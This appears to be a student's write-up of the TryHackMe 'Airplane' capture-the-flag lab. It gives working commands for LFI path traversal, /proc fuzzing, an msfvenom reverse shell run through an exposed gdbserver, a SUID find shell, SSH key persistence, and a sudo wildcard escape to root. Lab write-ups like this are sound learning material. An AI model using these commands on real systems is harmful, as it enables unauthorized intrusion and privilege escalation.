# TryHackMe Airplane CTF Write-up
  
**Target:** TryHackMe Airplane  
**Difficulty:** Medium  

---

## Note About Environment

I worked on this CTF lab over two different days (the day we discussed in class and another day). Because of this, the IP address in some step outputs or screenshots is different. 

On the first day during initial enumeration and exploit setup, my target IP was `10.81.177.225`. On the second day when I reconnected and logged in over SSH, the target machine had assigned IP `10.80.163.137`. Also, the lab machine disconnected a few times during my work, so I had to restart it and update my settings.

---

## Task Overview

My goal for this lab was to enumerate the machine, get a foothold, escalate privileges to user carlos, and finally obtain root access to capture both `user.txt` and `root.txt`.

---

## Step 1: Host Mapping

I started by deploying the target machine on TryHackMe and connecting my attack box to the VPN. 

I added the target IP `10.81.177.225` to my `/etc/hosts` file so I could use the hostname `airplane.thm` instead of typing the IP address every time.

```bash
sudo nano /etc/hosts
```

I added this line:
```text
10.81.177.225 airplane.thm
```

I tested the connection with ping:
```bash
ping -c 1 airplane.thm
```

---

## Step 2: Reconnaissance with Nmap

I first ran an Nmap port scan to discover all open TCP ports on the target system at `10.81.177.225`.

```bash
nmap -p- --min-rate 10000 -T4 10.81.177.225
```

I found three open ports:
* Port 22 (SSH)
* Port 6048 (Unknown service)
* Port 8000 (HTTP Web server)

Then I ran a detailed script and version scan on these open ports:

```bash
nmap -sC -sV -p22,6048,8000 10.81.177.225
```

![Nmap Port Scan](Screenshots/Recon1_Which_dors-are-oprn.png)

---

## Step 3: Web Investigation and LFI Exploitation

I opened my web browser and navigated to `http://airplane.thm:8000`.

I noticed the URL had a parameter structure like `http://airplane.thm:8000/?page=index.html`. This made me think the parameter `page` might be vulnerable to Local File Inclusion (LFI).

I tried to read the system `/etc/passwd` file by passing path traversal sequences:

```text
http://airplane.thm:8000/?page=../../../../etc/passwd
```

The server responded by displaying the contents of `/etc/passwd`. I identified local users on the system such as `hudson` and `carlos`.

![LFI User Info Part 1](Screenshots/Info_about_local_users1.png)

![LFI User Info Part 2](Screenshots/info_about_local_users_2.png)

---

## Step 4: Enumerating Processes via /proc

I wanted to find out what process was listening on port 6048. Since Linux exposes running process commands under `/proc/<PID>/cmdline`, I decided to use the LFI to check process IDs.

First, I generated a list of process IDs from 1 to 1000:

```bash
seq 1 1000 > pids.txt
```

Then I used Burp Intruder / Gobuster fuzzing to scan the PIDs through the LFI vulnerability:

```bash
gobuster fuzz -u "http://airplane.thm:8000/?page=../../../../../../proc/FUZZ/cmdline" -w pids.txt
```

I found that one process command line contained `gdbserver ... :6048`. This meant a GDB remote debugging server was listening on port 6048 without authentication.

![Finding Process on Port 6048](Screenshots/Burp-intruding-to-find-what-is-runing-on_port6048.png)

---

## Step 5: Exploiting GDB Server for Initial Shell

Now that I knew GDB server was running on port 6048, I created a reverse shell payload using `msfvenom`.

I checked my VPN IP address on `tun0` and ran:

```bash
msfvenom -p linux/x64/shell_reverse_tcp LHOST=10.8.x.x LPORT=4444 PrependFork=true -f elf -o shell.elf
```

I opened a second terminal and started a Netcat listener:

```bash
nc -lvnp 4444
```

![Netcat Listener](Screenshots/Listener.png)

I started GDB on my machine without loading default config files:

```bash
gdb -nx shell.elf
```

Inside GDB, I connected to the target remote GDB server at `10.81.177.225:6048`, uploaded my payload to `/dev/shm`, set it as the execution target, and executed it:

```text
target extended-remote 10.81.177.225:6048
remote put shell.elf /dev/shm/shell.elf
set remote exec-file /dev/shm/shell.elf
run
```

![GDB Payload Execution](Screenshots/gdb-nx_shell.elf.png)

My Netcat listener received the reverse shell connection, giving me access as user `hudson`.

---

## Step 6: Upgrading Shell and Escalating to Carlos

The shell was basic, so I stabilized it using Python 3:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

![Python Shell Upgrade](Screenshots/using_pyhton_3.png)

Next, I searched for binaries with SUID permissions:

```bash
find / -perm -4000 -type f 2>/dev/null
```

I noticed `/usr/bin/find` had the SUID bit set.

![SUID Binaries Discovery](Screenshots/SUID.png)

I exploited the SUID permissions on `find` using the `-exec` flag with shell preservation:

```bash
find . -exec /bin/sh -p \; -quit
```

I ran `whoami` and confirmed I had switched to user `carlos`.

I navigated to Carlos's home directory and printed `user.txt`:

```bash
cat /home/carlos/user.txt
```

![User Flag](Screenshots/user-flag.png)

---

## Step 7: Setting Up SSH Access

Because the lab disconnected, I had to restart the machine on the second day. The new IP assigned was `10.80.163.137`. I updated my `/etc/hosts` file with `10.80.163.137 airplane.thm`.

To make my session more stable, I generated an SSH key pair on my local machine:

```bash
ssh-keygen -t ed25519 -f airplane
```

![SSH Key Generation](Screenshots/ssh-keygen.png)

I copied the contents of `airplane.pub` and added it to Carlos's authorized keys file on the target machine:

```bash
mkdir -p /home/carlos/.ssh
echo 'public_key' >> /home/carlos/.ssh/authorized_keys
chmod 700 /home/carlos/.ssh
chmod 600 /home/carlos/.ssh/authorized_keys
```

![Adding SSH Public Key](Screenshots/ssh-pubkey.png)

Then I logged in directly as `carlos` via SSH:

```bash
ssh -i airplane carlos@airplane.thm
```

![SSH Login](Screenshots/ssh.png)

![SSH Session](Screenshots/using_ssh_insteadof_shell.png)

---

## Step 8: Privilege Escalation to Root

As user `carlos`, I checked my allowed `sudo` commands:

```bash
sudo -l
```

I saw that `carlos` could run `/usr/bin/ruby /root/*.rb` as root without a password (`NOPASSWD`).

Since the rule used a wildcard (`/root/*.rb`), I realized I could use path traversal (`..`) to bypass the path restriction while satisfying the wildcard check.

I created a payload file in `/tmp/exploit.rb`:

```bash
echo 'exec "/bin/sh"' > /tmp/exploit.rb
```

I ran the Ruby command using `sudo` with path traversal:

```bash
sudo /usr/bin/ruby /root/../tmp/exploit.rb
```

![Root Privilege Escalation](Screenshots/root.png)

I checked `whoami` and verified I became `root`.

Finally, I read the root flag:

```bash
cat /root/root.txt
```

![Root Flag](Screenshots/root_flag.png)

![TryHackMe Machine Completed](Screenshots/complete-tryhackme.png)

---

## Conclusion and Summary of Steps

1. **Reconnaissance:** Ran Nmap scan against `10.81.177.225` to discover open ports 22, 6048, and 8000.
2. **Web Enumeration:** Found LFI on port 8000 via `?page=../../../../etc/passwd`.
3. **Process Discovery:** Enumerated process IDs in `/proc` through LFI and discovered `gdbserver` running on port 6048.
4. **Initial Access:** Connected GDB to `10.81.177.225:6048`, uploaded ELF reverse shell payload, executed it, and obtained access as user `hudson`.
5. **Privilege Escalation (Hudson to Carlos):** Found SUID permission on `/usr/bin/find` and executed `/bin/sh -p` to become `carlos`.
6. **SSH Key Setup & Reconnection:** Added my public key to `/home/carlos/.ssh/authorized_keys` and logged in via SSH to `10.80.163.137`.
7. **Privilege Escalation (Carlos to Root):** Exploited `sudo` wildcard rule `/usr/bin/ruby /root/*.rb` using path traversal `/root/../tmp/exploit.rb` to execute shell as `root`.